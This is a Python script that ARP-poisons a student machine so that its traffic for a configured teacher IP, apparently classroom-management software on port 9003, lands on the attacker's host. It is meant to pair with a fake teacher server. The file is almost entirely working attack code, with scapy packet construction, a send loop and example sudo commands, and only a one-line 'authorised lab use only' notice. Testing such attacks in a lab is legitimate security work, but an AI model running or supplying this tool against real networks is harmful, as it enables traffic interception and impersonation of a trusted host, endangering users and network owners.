#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""arp_teacher_poison.py - put this host at the student's configured teacher IP (ARP level).

Optional companion to tools/fake_teacher_9003.py.  Requires scapy (`pip install scapy`)
and root/admin, and only works on a flat L2 segment (same VLAN/broadcast domain, no
dynamic ARP inspection / port security / static ARP / wireless client isolation).

It periodically tells the victim "teacher_ip is at <attacker mac>", so the victim's
9003 TCP connection (and everything else addressed to the teacher IP) lands on this
host.  Point fake_teacher_9003.py at the same teacher IP/port to answer the protocol.

    # 1) find the MACs first
    arp -a 192.168.1.200          # or: ip neigh show 192.168.1.200
    # 2) poison + run the fake teacher in another terminal
    sudo python tools/arp_teacher_poison.py --iface eth0 \
        --victim 192.168.1.57 --victim-mac aa:bb:cc:dd:ee:ff \
        --teacher-ip 192.168.1.200 --teacher-mac 11:22:33:44:55:66
    # 3) Ctrl-C restores the victim's cache

Authorised lab use only - ARP poisoning disturbs a live network.
"""

import argparse
import sys
import time

try:
    from scapy.all import ARP, Ether, sendp, get_if_hwaddr  # noqa: F401
except Exception:  # pragma: no cover - scapy is an optional dependency
    sendp = None


def build_poison(attacker_mac, victim_ip, victim_mac, spoof_ip):
    return (Ether(dst=victim_mac, src=attacker_mac) /
            ARP(op=2, hwsrc=attacker_mac, psrc=spoof_ip,
                hwdst=victim_mac, pdst=victim_ip))


def restore_packet(attacker_mac, victim_ip, victim_mac, spoof_ip, real_mac):
    return (Ether(dst=victim_mac, src=real_mac) /
            ARP(op=2, hwsrc=real_mac, psrc=spoof_ip,
                hwdst=victim_mac, pdst=victim_ip))


def main(argv=None):
    p = argparse.ArgumentParser(description="ARP-poison a student so it sends teacher traffic here")
    p.add_argument("--iface", required=True)
    p.add_argument("--victim", required=True, help="student IP")
    p.add_argument("--victim-mac", required=True)
    p.add_argument("--teacher-ip", required=True)
    p.add_argument("--teacher-mac", required=True, help="real teacher MAC, used for restore")
    p.add_argument("--interval", type=float, default=2.0)
    p.add_argument("--count", type=int, default=0, help="0 = until Ctrl-C")
    p.add_argument("--dry-run", action="store_true")
    args = p.parse_args(argv)

    if sendp is None:
        print("scapy is required: pip install scapy", file=sys.stderr)
        return 2

    attacker_mac = get_if_hwaddr(args.iface)
    print("attacker %s (%s) claims %s for victim %s" %
          (attacker_mac, args.iface, args.teacher_ip, args.victim))
    poison = build_poison(attacker_mac, args.victim, args.victim_mac, args.teacher_ip)
    if args.dry_run:
        poison.show()
        return 0
    try:
        n = 0
        while True:
            sendp(poison, iface=args.iface, verbose=False)
            n += 1
            print("[%s] poison #%d" % (time.strftime("%H:%M:%S"), n))
            if args.count and n >= args.count:
                break
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("restoring victim ARP cache ...")
    finally:
        rest = restore_packet(attacker_mac, args.victim, args.victim_mac,
                              args.teacher_ip, args.teacher_mac)
        for _ in range(3):
            sendp(rest, iface=args.iface, verbose=False)
            time.sleep(0.5)
        print("restore sent (3x)")
    return 0


if __name__ == "__main__":
    sys.exit(main())